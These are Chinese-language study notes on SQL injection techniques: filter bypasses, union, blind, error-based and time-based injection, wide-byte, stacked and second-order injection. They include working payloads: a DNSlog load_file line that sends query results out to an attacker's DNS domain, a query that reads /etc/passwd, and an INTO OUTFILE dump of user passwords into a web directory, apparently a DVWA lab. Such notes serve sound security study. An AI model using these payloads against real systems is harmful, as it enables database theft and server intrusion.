**过滤**
单引号、双引号、反斜杠、NULL 等特殊字符被转义。
绕过用16进制编码或ASCII，双写，大小写

**显注**
1. 数字型注入：直接就是数字类型不需要前后闭合引号
2. 字段型注入（字符型）：用引号包起来的
3. 联合查询注入：使用order by 2找数列——>union select 1,2找回显——>
	 用information_schema 查库/表/列，托出数据

**盲注**
substr是从1起始位子
limit是从0起始位置

1. 布尔型注入：不会有任何报错报错信息，只会显示是或不是没有
```
需要用到的函数：substr()、length()、limit、count()、group_concat()、user()、database()、ASCII()、if(,,)
```


2. 报错型注入：不会正常的显示内容，只能通过报错信息来回显内容
```
updatexml(1,concat(0x7e,要查的内容,0x7e),1)
extractvalue(1,concat(0x7e,要查的内容,0x7e))
```

3. 时间型注入：是通过延长来判断，注入的语句或信息是否正确（sleep()或benchmark()等函数）


**DNSlog注入（外带）**
把要查的数据拼进子域名，让目标服务器发起DNS查询，攻击者在自己可控的 DNS 日志平台看到这条解析记录，就拿到数据，不需要页面回显。
```
load_file(concat('//',(数据库语句),'.dnslog地址/abc'))
```
1. `concat(a,b,c)`
	 拼接字符串，把几段拼在一起。

2. `(数据库语句)`
	这里放一条子查询，例如 `select version()`、`select user()`，执行之后会得到一个结果，比如 `8.0.28`。


**宽字节注入**：通过GBK编码导致转义失败让分号逃逸达到注入效果例如：%df'
**堆叠注入**：可以执行多条sql语句用分号隔开（;）
**二次注入**：第一次先将恶意数据插入例如：admin'#。
		  第二次将恶意数据引出例如将admin用户的密码修改掉


**利用SQL注入读取文件**
利用load_file()函数可以读取数据库有权限读取的文件。
如，读/etc/passwd
```
1' and 1=2 union select 1,load_file('/etc/passwd');#
```

**利用SQL注入写入文件**
利用outfile函数可以在数据库有写权限的目录写入文件。
```
1' and 1=2 union select user,password from users into outfile
'/var/www/dvwaplus/1.bak'#
```
